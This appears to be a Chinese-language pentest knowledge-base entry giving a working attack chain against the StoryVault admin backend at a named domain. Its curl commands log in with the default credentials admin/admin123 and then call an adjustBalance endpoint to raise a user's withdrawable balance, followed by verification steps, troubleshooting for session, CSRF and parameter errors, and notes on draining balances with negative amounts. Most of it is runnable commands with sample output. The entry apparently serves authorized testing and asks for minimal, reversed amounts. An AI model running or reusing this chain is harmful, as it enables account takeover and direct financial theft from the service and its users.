# StoryVault 后台 /backs/user/adjustBalance 任意修改用户可提现余额

> 同一产品的后台登录链路（弱口令 admin/admin123 → 超管会话）已单独入库：
> `storyvault-管理后台-thinkphp-登录接口-backs-login-dologin-弱口令-admin`（KB id=530）。
> 本条只讲**写操作**：登录后的资金调额原语。

## 1. 前置条件

- 管理后台会话（默认口令 `admin/admin123`，无验证码、无 Google 2FA）
- 请求必须带 `Host: www.storyvault.vip` 且走 **https**（80 端口会 301）
- DNS 不通或需固定源站时用 `curl --resolve`；会话可能绑出口 IP，全程保持同一出口
- 一个业务用户标识（后台用户列表可查）

## 2. 攻击链（四步，每步都有回显）

```bash
IP=<源站IP>
H="--resolve www.storyvault.vip:443:$IP --noproxy *"

# 2.1 登录
curl -ski $H -X POST https://www.storyvault.vip/backs/login/doLogin \
  -d 'username=admin&password=admin123'
# HTTP/1.1 200
# Set-Cookie: PHPSESSID=<REDACTED>
# {"code":200,"msg":"登录成功","data":[]}

# 2.2 定位用户 + 基线余额
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  'https://www.storyvault.vip/backs/user/index?_json=1&page=1&pageSize=15&keyword=<用户名>'
# {"code":200,"data":{"total":1,"list":[
#   {"id":9,"uid":"10008","balance":"0.800000", ...}
# ]}}
# 注意：调额接口用的是记录 id（9），不是 uid（10008）

# 2.3 调整可提现余额（asset_type=withdraw）
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  -X POST https://www.storyvault.vip/backs/user/adjustBalance \
  -d 'id=9&asset_type=withdraw&amount=30.5&remark=artex_probe'
# {"code":200,"msg":"余额调整成功"}

# 2.4 回读（三方一致才算真的入账）
curl -sk -H 'Authorization: Bearer <用户JWT>' https://<业务API域名>/api/wallet/info
# "withdraw_balance":"31.400000"   ← 改前 0.900000（增量恰为 +30.5）
curl -sk -H 'Authorization: Bearer <用户JWT>' https://<业务API域名>/api/user/asset
# 资产明细同步变化
curl -sk $H -b 'PHPSESSID=<REDACTED>' \
  'https://www.storyvault.vip/backs/user/index?_json=1&page=1&pageSize=15&keyword=<用户名>'
# balance "0.800000" → "31.400000"
```

## 3. 判据

| 层 | 成立判据 |
|---|---|
| 接口层 | `POST /backs/user/adjustBalance` → HTTP 200 + `{"code":200,"msg":"余额调整成功"}` |
| 业务层 | 同一用户 JWT 调 `/api/wallet/info`，`withdraw_balance` 增量 == `amount`（浮点容差内） |
| 后台层 | `/backs/user/index?_json=1` 中该用户 `balance` 同步变化 |
| 结论 | 三处一致 = 服务端真实入账；仅接口回包 200 不能定论 |

基线口径提醒：本次观测到后台列表 `balance=0.800000` 与业务钱包 `withdraw_balance=0.900000` 存在 0.1 的字段差（不同资产账户/取整口径）。**基线以业务 API 为准**，调额后用同一接口回读、算差值，避免拿两个不同口径的数字对比产生误报。

## 4. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 302 回登录页 | PHPSESSID 未带、被顶号、或会话绑出口 IP；固定出口重新登录 |
| `code:400` 参数错误 | `asset_type` 枚举不对，或 `id` 传成了 `uid`；先看用户详情页/响应字段确认 |
| 调额成功但业务侧不变 | 后台与业务库不同步/有缓存；或 `asset_type` 改的是另一本账（本金/佣金） |
| 403 或提示需要确认 | 存在操作审批/csrf；先 `GET /backs/user/detail?id=<id>` 取 token 再提交 |
| 金额被截断 | 字段为 decimal，保留 ≤6 位小数 |
| 所有后台接口 302 | 路由前缀不同：登录接口无 `admin.php` 前缀（`/backs/login/doLogin`），管理页才有 |

## 5. 影响与注意事项

- 超管可直接给自己/任意用户增加可提现余额，配合提现链路即造成真实资金损失；也可负数扣减（若服务端不校验下限）造成用户资产归零。
- 属于「后台功能级越权 + 业务逻辑缺陷」：服务端只校验会话，不校验操作人角色、额度上限、审批流水。
- 该接口无审批、无二次确认、无金额上限（本次单笔 +30.5 直接生效）。
- 验证时使用最小金额并与授权方约定冲正；不要继续走提现/转账把验证动作变成实际资金转移。
